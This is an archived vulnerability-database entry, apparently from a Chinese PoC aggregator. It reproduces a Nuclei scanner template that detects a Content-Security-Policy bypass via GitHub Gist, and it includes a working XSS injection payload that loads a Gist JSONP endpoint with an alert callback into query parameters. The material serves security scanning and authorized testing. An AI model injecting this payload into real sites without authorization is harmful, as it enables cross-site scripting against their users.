---
title: 'github-gist-csp-bypass: Content-Security-Policy Bypass - GitHub Gist'
cve: ''
severity: 中危
type: ''
vendor: ''
product: github-gist
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/github-gist-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/oN1Tleqm8u_wp57hj_EQ42PqE17z59S80jWgfqR-HBOmxHRc_uDhkLxOFgnvBui-78e1RLWGDYWB3wfYOBz4joySbmNSbnO-TWbfPkNb8gVNukU7O5qr
references:
- https://gist.github.com/felmoltor/95e77cd4bccc266562613f94eca7630b
- https://gist.github.com/dun4n/8568654
- https://gist.github.com/davidgilbertson/132497d7e0a9a815b150e35d44660893
- https://gist.github.com/206a814dc2e679cf496d
- https://gist.github.com/oscarychen/c840ac6c4635b70101a16767e8a569a5
- https://gist.github.com/eligrey/7364d0a98f6ab81174ae2c358e0e125f
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://github.com/renniepak/CSPBypass
- https://github.com/PortSwigger/csp-bypass
---

# github-gist-csp-bypass: Content-Security-Policy Bypass - GitHub Gist

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oN1Tleqm8u_wp57hj_EQ42PqE17z59S80jWgfqR-HBOmxHRc_uDhkLxOFgnvBui-78e1RLWGDYWB3wfYOBz4joySbmNSbnO-TWbfPkNb8gVNukU7O5qr) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：github-gist
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: github-gist-csp-bypass

info:
  name: Content-Security-Policy Bypass - GitHub Gist
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,github-gist,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "github.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: github_gist_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://gist.github.com/renniepak/e7afcd7e727e1a0c481d955ba10441a9.json?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "github_gist_csp_xss == true"
# digest: 4b0a00483046022100b3fb8e6539b2cf934022da9b84e4c85bdbf9178491e5ccd7269f8d50eed651d0022100b2d6ff94845833cf514dffc450b592cedd706f4c338676c122322a7cd4eded72:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_github-gist-csp-bypass-content-security-policy-bypass-github-gist.yaml`](../../pocs/2025/2025_github-gist-csp-bypass-content-security-policy-bypass-github-gist.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/github-gist-csp-bypass.yaml
- https://gist.github.com/felmoltor/95e77cd4bccc266562613f94eca7630b
- https://gist.github.com/dun4n/8568654
- https://gist.github.com/davidgilbertson/132497d7e0a9a815b150e35d44660893
- https://gist.github.com/206a814dc2e679cf496d
- https://gist.github.com/oscarychen/c840ac6c4635b70101a16767e8a569a5
- https://gist.github.com/eligrey/7364d0a98f6ab81174ae2c358e0e125f
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://github.com/renniepak/CSPBypass
- https://github.com/PortSwigger/csp-bypass
